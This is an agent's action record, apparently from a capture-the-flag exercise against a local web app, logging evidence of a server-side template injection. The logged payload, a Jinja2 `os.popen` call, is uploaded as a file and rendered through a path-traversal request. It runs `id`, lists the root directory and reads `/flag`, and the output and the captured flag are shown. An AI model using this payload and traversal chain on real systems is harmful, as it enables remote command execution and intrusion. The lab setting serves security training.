# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体: http://127.0.0.1:32931/error (SSTI) + /update_profile (上传). 动作: 上传 pwn1.html 内容 `{{ cycler.__init__.__globals__.os.popen('id; ls -la /; cat /flag ...').read() }}` 到 static/images/, 再 GET /error?error_type=../images/pwn1.html. 观测: HTTP 200 页面回显 `uid=33(www-data) gid=33(www-data) groups=33(www-data)`, 根目录含 `-rw-r--r-- 1 root root 42 flag`, 并输出 `flag{61136ced-0d3f-41f6-893f-a0a8a02da41b}`. 控制含义: SSTI 升级为以 www-data 身份任意命令执行, 已取得目标 flag, 任务目标达成.","evidence_id":"ssti-rce-flag","tool_name":"bash"}
```

